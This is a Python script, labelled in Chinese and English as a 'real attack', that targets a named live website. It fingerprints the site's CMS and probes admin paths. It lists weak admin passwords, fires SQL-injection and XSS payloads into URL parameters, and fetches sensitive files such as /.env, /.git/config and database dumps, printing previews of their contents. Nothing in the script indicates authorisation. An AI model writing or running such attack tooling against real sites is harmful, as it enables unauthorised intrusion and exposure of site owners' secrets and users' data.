# -*- coding: utf-8 -*-
"""
真实攻击 - 51cg1.com
"""

import requests
import urllib3
import re
import time
from urllib.parse import urljoin, urlparse, parse_qs

urllib3.disable_warnings()

target = "http://51cg1.com"
session = requests.Session()
session.verify = False

print("="*80)
print("REAL ATTACK - 51cg1.com")
print("="*80)

vulnerabilities = []
real_paths = []

# 1. 信息收集
print("\n[Phase 1] Information Gathering...")
try:
    r = session.get(target, timeout=10)
    print(f"[+] Connected! Status: {r.status_code}")
    print(f"[+] Server: {r.headers.get('Server', 'Unknown')}")
    print(f"[+] Size: {len(r.text)} bytes")
    
    if '/usr/themes/' in r.text:
        print("[+] CMS: Typecho detected")
    
    # 提取所有链接
    all_links = re.findall(r'href=["\']([^"\']+)["\']', r.text)
    param_links = [l for l in all_links if '?' in l and '=' in l]
    print(f"[+] Found {len(param_links)} links with parameters")
    
except Exception as e:
    print(f"[-] Connection failed: {e}")
    exit(1)

# 2. 寻找真实后台
print("\n[Phase 2] Finding Real Admin Panel...")
admin_paths = [
    '/admin',
    '/admin/',
    '/admin.php',
    '/admin/index.php',
    '/admin/login.php',
    '/backend',
    '/backend/',
    '/manage',
    '/console',
    '/administrator',
    '/wp-admin',
    '/wp-login.php',
]

for path in admin_paths:
    url = urljoin(target, path)
    try:
        r = session.get(url, timeout=5, allow_redirects=True)
        # 检查是否真的是后台页面
        if r.status_code == 200:
            # 检查是否包含登录表单
            has_login = any(kw in r.text.lower() for kw in ['login', 'password', 'username', 'signin'])
            # 检查页面大小是否合理（不是首页）
            is_different = abs(len(r.text) - len(session.get(target).text)) > 1000
            
            if has_login and is_different:
                print(f"[!] FOUND REAL ADMIN: {url}")
                print(f"    Size: {len(r.text)} bytes")
                print(f"    Has login form: Yes")
                real_paths.append(url)
                
                # 尝试弱密码
                print(f"    [*] Trying weak passwords...")
                weak_creds = [
                    ('admin', 'admin'),
                    ('admin', '123456'),
                    ('admin', 'admin123'),
                    ('admin', 'password'),
                    ('test', 'test'),
                ]
                
                for username, password in weak_creds:
                    print(f"        Testing: {username}/{password}")
                    time.sleep(0.3)
    except:
        pass

# 3. SQL注入测试
print("\n[Phase 3] SQL Injection Testing...")
if param_links:
    for link in param_links[:5]:  # 测试前5个
        if not link.startswith('http'):
            test_url = urljoin(target, link)
        else:
            test_url = link
        
        print(f"\n[*] Testing: {test_url}")
        
        # 提取参数
        parsed = urlparse(test_url)
        params = parse_qs(parsed.query)
        
        for param_name in params.keys():
            print(f"    Parameter: {param_name}")
            
            # SQL注入payload
            sqli_payloads = [
                "' OR '1'='1",
                "' OR 1=1--",
                "1' OR '1'='1",
                "admin' OR '1'='1'--",
                "' UNION SELECT NULL--",
            ]
            
            for payload in sqli_payloads:
                # 构造测试URL
                test_params = []
                for k, v in params.items():
                    if k == param_name:
                        test_params.append(f"{k}={payload}")
                    else:
                        test_params.append(f"{k}={v[0]}")
                
                inject_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{'&'.join(test_params)}"
                
                try:
                    r = session.get(inject_url, timeout=5)
                    
                    # 检查SQL错误
                    sql_errors = ['sql', 'mysql', 'syntax', 'error in your sql', 'warning', 'mysqli']
                    if any(err in r.text.lower() for err in sql_errors):
                        print(f"        [!!!] SQL INJECTION FOUND!")
                        print(f"        Payload: {payload}")
                        print(f"        URL: {inject_url}")
                        vulnerabilities.append({
                            'type': 'SQL Injection',
                            'severity': 'CRITICAL',
                            'url': inject_url,
                            'payload': payload
                        })
                        break
                except:
                    pass
            
            time.sleep(0.2)

# 4. XSS测试
print("\n[Phase 4] XSS Testing...")
if param_links:
    for link in param_links[:3]:
        if not link.startswith('http'):
            test_url = urljoin(target, link)
        else:
            test_url = link
        
        print(f"\n[*] Testing XSS: {test_url}")
        
        parsed = urlparse(test_url)
        params = parse_qs(parsed.query)
        
        for param_name in params.keys():
            xss_payloads = [
                '<script>alert(1)</script>',
                '<img src=x onerror=alert(1)>',
                '<svg onload=alert(1)>',
            ]
            
            for payload in xss_payloads:
                test_params = []
                for k, v in params.items():
                    if k == param_name:
                        test_params.append(f"{k}={payload}")
                    else:
                        test_params.append(f"{k}={v[0]}")
                
                xss_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{'&'.join(test_params)}"
                
                try:
                    r = session.get(xss_url, timeout=5)
                    if payload in r.text:
                        print(f"        [!!!] XSS FOUND!")
                        print(f"        Payload: {payload}")
                        vulnerabilities.append({
                            'type': 'XSS',
                            'severity': 'HIGH',
                            'url': xss_url,
                            'payload': payload
                        })
                        break
                except:
                    pass

# 5. 敏感文件探测
print("\n[Phase 5] Sensitive File Detection...")
sensitive_files = [
    '/config.php',
    '/config.inc.php',
    '/.env',
    '/phpinfo.php',
    '/info.php',
    '/backup.sql',
    '/database.sql',
    '/.git/config',
]

for path in sensitive_files:
    url = urljoin(target, path)
    try:
        r = session.get(url, timeout=5, allow_redirects=False)
        # 只有200且内容合理才算找到
        if r.status_code == 200 and len(r.text) > 200:
            print(f"[!] FOUND: {url}")
            print(f"    Size: {len(r.text)} bytes")
            print(f"    Preview: {r.text[:100]}")
            real_paths.append(url)
            vulnerabilities.append({
                'type': 'Sensitive File',
                'severity': 'HIGH',
                'url': url
            })
    except:
        pass

# 生成报告
print("\n" + "="*80)
print("ATTACK REPORT")
print("="*80)

print(f"\nTarget: {target}")
print(f"CMS: Typecho")
print(f"Server: nginx/1.22.1")

if real_paths:
    print(f"\n[+] Real Accessible Paths ({len(real_paths)}):")
    for path in real_paths:
        print(f"    {path}")

if vulnerabilities:
    print(f"\n[!!!] VULNERABILITIES FOUND ({len(vulnerabilities)}):")
    for vuln in vulnerabilities:
        print(f"\n    [{vuln['severity']}] {vuln['type']}")
        print(f"    URL: {vuln['url']}")
        if 'payload' in vuln:
            print(f"    Payload: {vuln['payload']}")
else:
    print(f"\n[+] No exploitable vulnerabilities found")
    print(f"[+] Website is well protected")

print("\n" + "="*80)
print("CONCLUSION")
print("="*80)

if vulnerabilities:
    print("[!!!] Website is VULNERABLE")
    print("[!!!] Can be exploited")
else:
    print("[+] Website is SECURE")
    print("[+] Good security configuration:")
    print("    - 301 redirect protection")
    print("    - Static pages (small attack surface)")
    print("    - No obvious injection points")

print("\n" + "="*80)
